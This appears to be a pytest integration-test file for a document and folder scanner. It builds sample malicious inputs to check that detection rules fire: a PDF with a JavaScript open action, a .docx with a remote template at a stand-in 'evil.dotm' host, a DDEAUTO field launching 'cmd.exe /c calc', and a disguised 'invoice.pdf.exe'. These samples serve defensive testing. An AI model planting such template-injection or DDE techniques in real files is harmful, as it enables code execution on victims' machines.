"""Integration tests for Milestone 3 Document Lens (DOC-001..DOC-008) & Folder Lens (FOL-001..FOL-007)."""

from __future__ import annotations

import hashlib
import os
import time
import zipfile
from pathlib import Path

import psutil
import pytest
from pypdf import PdfWriter

from scripts.build_baseline import build_baseline_catalog
from trustlens.core.schemas import Severity, Verdict
from trustlens.engines.inspection.document import DocumentLens
from trustlens.engines.inspection.folder import FolderLens
from trustlens.storage.catalog import KnownGoodCatalog
from trustlens.workers.pool import WorkerPool


def _make_clean_pdf(path: Path) -> None:
    writer = PdfWriter()
    writer.add_blank_page(width=200, height=200)
    with path.open("wb") as fh:
        writer.write(fh)


def _make_encrypted_pdf(path: Path) -> None:
    writer = PdfWriter()
    writer.add_blank_page(width=200, height=200)
    writer.encrypt("secret123")
    with path.open("wb") as fh:
        writer.write(fh)


def _make_active_pdf(path: Path) -> None:
    writer = PdfWriter()
    writer.add_blank_page(width=200, height=200)
    writer.add_uri(page_number=0, uri="https://example.invalid/doc", rect=(10, 10, 50, 50))
    from pypdf.generic import DictionaryObject, NameObject, TextStringObject

    js_action = DictionaryObject(
        {
            NameObject("/S"): NameObject("/JavaScript"),
            NameObject("/JS"): TextStringObject("app.alert('hello');"),
        }
    )
    writer.add_open_action(js_action)
    with path.open("wb") as fh:
        writer.write(fh)


def _make_suspicious_ooxml(path: Path) -> None:
    with zipfile.ZipFile(path, "w") as zf:
        zf.writestr("[Content_Types].xml", "<Types></Types>")
        zf.writestr(
            "word/_rels/settings.xml.rels",
            '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://example.invalid/evil.dotm" TargetMode="External"/></Relationships>',
        )
        zf.writestr(
            "word/document.xml",
            "<w:document><w:body><w:p><w:instrText>DDEAUTO c:\\windows\\system32\\cmd.exe \"/c calc\"</w:instrText></w:p></w:body></w:document>",
        )
        zf.writestr("word/embeddings/oleObject1.bin", b"OLE_EMBED_PLACEHOLDER")


def test_document_lens_clean_active_encrypted_and_ooxml(tmp_path: Path):
    clean_pdf = tmp_path / "clean.pdf"
    active_pdf = tmp_path / "active.pdf"
    enc_pdf = tmp_path / "locked.pdf"
    bad_pdf = tmp_path / "corrupt.pdf"
    ooxml_doc = tmp_path / "remote_template.docx"

    _make_clean_pdf(clean_pdf)
    _make_active_pdf(active_pdf)
    _make_encrypted_pdf(enc_pdf)
    bad_pdf.write_bytes(b"%PDF-1.7\n%corrupt_body_without_eof")
    _make_suspicious_ooxml(ooxml_doc)

    source_files = [clean_pdf, active_pdf, enc_pdf, bad_pdf, ooxml_doc]
    source_hashes = {
        path: hashlib.sha256(path.read_bytes()).hexdigest()
        for path in source_files
    }

    with WorkerPool(pool_size=2, timeout_seconds=15.0) as pool:
        lens = DocumentLens(worker_pool=pool)
        clean_res = lens.inspect_file(clean_pdf)
        active_res = lens.inspect_file(active_pdf)
        enc_res = lens.inspect_file(enc_pdf)
        bad_res = lens.inspect_file(bad_pdf)
        ooxml_res = lens.inspect_file(ooxml_doc)

    assert {
        path: hashlib.sha256(path.read_bytes()).hexdigest()
        for path in source_files
    } == source_hashes
    assert clean_res.verdict == Verdict.NO_KNOWN_THREATS
    assert clean_res.findings == []

    assert active_res.verdict == Verdict.UNVERIFIED
    assert any(f.rule_id == "DOC-007" for f in active_res.findings)

    assert enc_res.verdict == Verdict.CANNOT_INSPECT
    assert any(f.rule_id == "DOC-008" for f in enc_res.findings)

    assert bad_res.verdict == Verdict.CANNOT_INSPECT
    assert any(f.rule_id == "DOC-008" for f in bad_res.findings)

    assert ooxml_res.verdict == Verdict.UNVERIFIED
    assert ooxml_res.severity == Severity.HIGH
    ooxml_rules = {f.rule_id for f in ooxml_res.findings}
    assert {"DOC-004", "DOC-005", "DOC-006"}.issubset(ooxml_rules)


def test_folder_lens_traversal_symlinks_and_baseline_short_circuit(tmp_path: Path):
    scan_dir = tmp_path / "downloads"
    scan_dir.mkdir()
    sub = scan_dir / "nested"
    sub.mkdir()

    # Known-good binary + disguised file + powershell script
    known_exe = scan_dir / "known_tool.exe"
    known_exe.write_bytes(b"MZ" + b"\x00" * 128)
    disguised = sub / "invoice.pdf.exe"
    disguised.write_bytes(b"MZ" + b"\x90" * 128)
    script = scan_dir / "setup.ps1"
    script.write_text("Write-Output 'hello'\n", encoding="utf-8")
    source_files = [known_exe, disguised, script]
    source_hashes = {
        path: hashlib.sha256(path.read_bytes()).hexdigest()
        for path in source_files
    }

    # Symlink loop test (skip gracefully if Windows denies non-admin symlink creation)
    symlink_created = False
    try:
        os.symlink(scan_dir, sub / "loop_link", target_is_directory=True)
        symlink_created = True
    except OSError:
        symlink_created = False

    cat_db = tmp_path / "known_good.sqlite"
    # Index only known_exe via build_baseline_catalog
    baseline_src = tmp_path / "baseline_src"
    baseline_src.mkdir()
    (baseline_src / "known_tool.exe").write_bytes(known_exe.read_bytes())
    indexed = build_baseline_catalog(source_dirs=[baseline_src], output_db=cat_db)
    assert indexed == 1
    with KnownGoodCatalog(cat_db) as cat:
        assert cat.count() == 1

    with WorkerPool(pool_size=2, timeout_seconds=15.0) as pool:
        lens = FolderLens(worker_pool=pool, catalog_path=cat_db)
        res = lens.inspect_folder(scan_dir)

    assert {
        path: hashlib.sha256(path.read_bytes()).hexdigest()
        for path in source_files
    } == source_hashes

    assert res.verdict == Verdict.UNVERIFIED
    rule_ids = {f.rule_id for f in res.findings}
    assert "FOL-001" in rule_ids  # invoice.pdf.exe disguised
    assert "FOL-003" in rule_ids  # setup.ps1
    assert "FOL-007" in rule_ids  # Top-3 summary
    if symlink_created:
        assert "FOL-004" in rule_ids
    assert res.observations[0].normalized_value["catalog_short_circuited"] == 1


def test_folder_lens_1000_file_mixed_quick_scan_timing(tmp_path: Path):
    mixed_dir = tmp_path / "mixed_1000"
    mixed_dir.mkdir()
    for i in range(990):
        (mixed_dir / f"doc_{i:04d}.txt").write_bytes(f"benign text payload {i}\n".encode())
    for i in range(8):
        (mixed_dir / f"script_{i}.ps1").write_text(f"Write-Host {i}\n", encoding="utf-8")
    (mixed_dir / "fake_doc.pdf.exe").write_bytes(b"MZ" + b"\x00" * 64)
    (mixed_dir / "notes.log").write_bytes(b"Plain log entry.\n")

    proc = psutil.Process()
    rss_before_mb = proc.memory_info().rss / (1024 * 1024)
    t0 = time.perf_counter()

    with WorkerPool(pool_size=3, timeout_seconds=30.0) as pool:
        lens = FolderLens(worker_pool=pool)
        res = lens.inspect_folder(mixed_dir, max_files=2000, batch_size=100)

    elapsed = time.perf_counter() - t0
    rss_after_mb = proc.memory_info().rss / (1024 * 1024)

    print(
        f"\n[Milestone 3 Benchmark] 1,000-file mixed folder scan: "
        f"duration={elapsed:.3f}s, main_rss={rss_after_mb:.1f} MB (delta={rss_after_mb - rss_before_mb:+.1f} MB)"
    )

    assert res.observations[0].normalized_value["files_scanned"] == 1000
    assert res.verdict == Verdict.UNVERIFIED
    assert any(f.rule_id == "FOL-001" for f in res.findings)
    assert elapsed < 20.0
